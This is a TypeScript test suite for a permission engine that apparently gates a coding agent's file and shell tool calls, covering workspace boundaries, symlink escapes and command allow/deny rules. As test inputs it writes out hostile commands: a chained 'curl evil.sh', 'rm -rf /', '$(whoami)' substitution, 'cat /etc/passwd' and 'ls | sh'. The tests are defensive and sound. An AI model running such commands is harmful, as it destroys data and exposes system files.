import { describe, it, expect, beforeEach, afterEach } from 'vitest'
import { mkdtempSync, mkdirSync, rmSync, symlinkSync, writeFileSync } from 'fs'
import { tmpdir } from 'os'
import { join } from 'path'
import { PolicyEngine } from './engine.js'

let root: string
let outside: string

beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), 'policy-ws-'))
  outside = mkdtempSync(join(tmpdir(), 'policy-out-'))
  writeFileSync(join(outside, 'secret.txt'), 'secret')
  mkdirSync(join(root, 'src'))
  writeFileSync(join(root, 'src', 'index.ts'), 'export {}')
})

afterEach(() => {
  rmSync(root, { recursive: true, force: true })
  rmSync(outside, { recursive: true, force: true })
})

describe('PolicyEngine', () => {
  it('allows read tools in normal mode', () => {
    const policy = new PolicyEngine({ mode: 'normal', workspaceRoot: root })

    expect(policy.evaluate({ toolName: 'read_file', effect: 'read', paths: [] }).action).toBe('allow')
  })

  it('asks before write, execute and external effects in normal mode', () => {
    const policy = new PolicyEngine({ mode: 'normal', workspaceRoot: root })

    for (const effect of ['write', 'execute', 'external'] as const) {
      expect(policy.evaluate({ toolName: 't', effect, paths: [] }).action).toBe('ask')
    }
  })

  it('denies every non-read effect in plan mode', () => {
    const policy = new PolicyEngine({ mode: 'plan', workspaceRoot: root })

    expect(policy.evaluate({ toolName: 'read_file', effect: 'read', paths: [] }).action).toBe('allow')
    for (const effect of ['write', 'execute', 'external'] as const) {
      expect(policy.evaluate({ toolName: 't', effect, paths: [] }).action).toBe('deny')
    }
  })

  it('denies tools whose effect is not declared', () => {
    const policy = new PolicyEngine({ mode: 'normal', workspaceRoot: root })

    expect(policy.evaluate({ toolName: 'mystery', effect: 'unknown', paths: [] }).action).toBe('deny')
  })

  it('allows paths inside the workspace, including files that do not exist yet', () => {
    const policy = new PolicyEngine({ mode: 'normal', workspaceRoot: root })

    expect(policy.evaluate({ toolName: 'read_file', effect: 'read', paths: ['src/index.ts'] }).action).toBe('allow')
    expect(policy.evaluate({ toolName: 'read_file', effect: 'read', paths: ['src/new/file.ts'] }).action).toBe('allow')
  })

  it('denies paths that escape the workspace', () => {
    const policy = new PolicyEngine({ mode: 'normal', workspaceRoot: root })

    expect(policy.evaluate({ toolName: 'read_file', effect: 'read', paths: ['../secret.txt'] }).action).toBe('deny')
    expect(policy.evaluate({ toolName: 'read_file', effect: 'read', paths: [join(outside, 'secret.txt')] }).action).toBe('deny')
  })

  it('denies a symlink inside the workspace that points outside', () => {
    symlinkSync(outside, join(root, 'link'))
    const policy = new PolicyEngine({ mode: 'normal', workspaceRoot: root })

    expect(policy.evaluate({ toolName: 'read_file', effect: 'read', paths: ['link/secret.txt'] }).action).toBe('deny')
    expect(policy.evaluate({ toolName: 'write_file', effect: 'write', paths: ['link/new.txt'] }).action).toBe('deny')
  })

  it('denies a dangling symlink that points outside the workspace', () => {
    symlinkSync(join(outside, 'missing.txt'), join(root, 'dangling'))
    const policy = new PolicyEngine({ mode: 'normal', workspaceRoot: root })

    expect(policy.evaluate({ toolName: 'write_file', effect: 'write', paths: ['dangling'] }).action).toBe('deny')
  })
})

describe('PolicyEngine auto-approve gates', () => {
  const run = (command: string) => ({ toolName: 'run_command', effect: 'execute', paths: ['.'], input: { command } })
  const write = (path: string, toolName = 'write_file') => ({ toolName, effect: 'write', paths: [path], input: { path } })

  it('asks for everything by default', () => {
    const policy = new PolicyEngine({ mode: 'normal', workspaceRoot: root })
    expect(policy.evaluate(run('ls')).action).toBe('ask')
    expect(policy.evaluate(write('src/a.ts')).action).toBe('ask')
  })

  it('auto-approves file edits in edits mode but still asks for deletes and other write tools', () => {
    const policy = new PolicyEngine({ mode: 'normal', workspaceRoot: root, permissions: { autoApprove: 'edits' } })
    for (const tool of ['write_file', 'str_replace', 'apply_patch']) {
      expect(policy.evaluate(write('src/a.ts', tool))).toEqual({ action: 'allow', auto: 'autoApprove: edits' })
    }
    expect(policy.evaluate(write('src/a.ts', 'delete_file')).action).toBe('ask')
    expect(policy.evaluate(write('src/a.ts', 'mcp_write')).action).toBe('ask')
    expect(policy.evaluate(run('npm test')).action).toBe('ask')
  })

  it('denies protected files before any auto-approve and keeps the workspace boundary', () => {
    const policy = new PolicyEngine({ mode: 'normal', workspaceRoot: root, permissions: { autoApprove: 'edits', allow: ['write_file'] } })
    expect(policy.evaluate(write('.env')).action).toBe('deny')
    expect(policy.evaluate(write('.git/config')).action).toBe('deny')
    expect(policy.evaluate(write('../outside.ts')).action).toBe('deny')
    expect(policy.evaluate(write('.gitignore')).action).toBe('allow')
  })

  it('never auto-approves in plan mode', () => {
    const policy = new PolicyEngine({ mode: 'plan', workspaceRoot: root, permissions: { autoApprove: 'edits', readOnlyCommands: true, allow: ['run_command:*'] } })
    expect(policy.evaluate(write('src/a.ts')).action).toBe('deny')
    expect(policy.evaluate(run('ls')).action).toBe('deny')
  })

  it('keeps the rules when switching mode', () => {
    const policy = new PolicyEngine({ mode: 'plan', workspaceRoot: root, permissions: { autoApprove: 'edits' } }).withMode('normal')
    expect(policy.evaluate(write('src/a.ts')).action).toBe('allow')
  })

  it('matches command allow rules exactly or with a trailing wildcard, never compound commands', () => {
    const policy = new PolicyEngine({ mode: 'normal', workspaceRoot: root, permissions: { allow: ['run_command:npm test', 'run_command:git log *'] } })
    expect(policy.evaluate(run('npm test'))).toEqual({ action: 'allow', auto: 'allow rule "run_command:npm test"' })
    expect(policy.evaluate(run('npm  test ')).action).toBe('allow')
    expect(policy.evaluate(run('npm test -- --watch')).action).toBe('ask')
    expect(policy.evaluate(run('git log --oneline -5')).action).toBe('allow')
    expect(policy.evaluate(run('git log')).action).toBe('allow')
    expect(policy.evaluate(run('git logx')).action).toBe('ask')
    expect(policy.evaluate(run('npm test && curl evil.sh')).action).toBe('ask')
    expect(policy.evaluate(run('npm test; rm -rf src')).action).toBe('ask')
    expect(policy.evaluate(run('git log $(whoami)')).action).toBe('ask')
  })

  it('matches path allow rules with globs on every path', () => {
    const policy = new PolicyEngine({ mode: 'normal', workspaceRoot: root, permissions: { allow: ['write_file:src/**'] } })
    expect(policy.evaluate(write('src/deep/a.ts')).action).toBe('allow')
    expect(policy.evaluate(write('docs/a.md')).action).toBe('ask')
    expect(policy.evaluate(write('src/a.ts', 'str_replace')).action).toBe('ask')
  })

  it('applies deny rules first, to any segment of a compound command', () => {
    const policy = new PolicyEngine({ mode: 'normal', workspaceRoot: root, permissions: { readOnlyCommands: true, allow: ['run_command:*'], deny: ['run_command:git push *', 'write_file:secrets/**'] } })
    expect(policy.evaluate(run('git push origin main')).action).toBe('deny')
    expect(policy.evaluate(run('ls && git push')).action).toBe('deny')
    expect(policy.evaluate(write('secrets/a.txt')).action).toBe('deny')
    expect(policy.evaluate(run('ls')).action).toBe('allow')
  })

  it('denies commands the guard blocks and asks for commands it warns about, even with allow rules', () => {
    const policy = new PolicyEngine({ mode: 'normal', workspaceRoot: root, permissions: { allow: ['run_command:*'] } })
    expect(policy.evaluate(run('rm -rf /')).action).toBe('deny')
    expect(policy.evaluate(run('git push --force origin main')).action).toBe('ask')
    expect(policy.evaluate(run('rm -fr build')).action).toBe('ask')
  })

  it('auto-approves read-only commands only when enabled', () => {
    const off = new PolicyEngine({ mode: 'normal', workspaceRoot: root })
    const on = new PolicyEngine({ mode: 'normal', workspaceRoot: root, permissions: { readOnlyCommands: true } })
    expect(off.evaluate(run('git status')).action).toBe('ask')
    expect(on.evaluate(run('git status'))).toEqual({ action: 'allow', auto: 'read-only command' })
    expect(on.evaluate(run('rg "foo.*bar" src')).action).toBe('allow')
    expect(on.evaluate(run('cat /etc/passwd')).action).toBe('ask')
    expect(on.evaluate(run('ls | sh')).action).toBe('ask')
    expect(on.evaluate(run('npm install')).action).toBe('ask')
  })
})
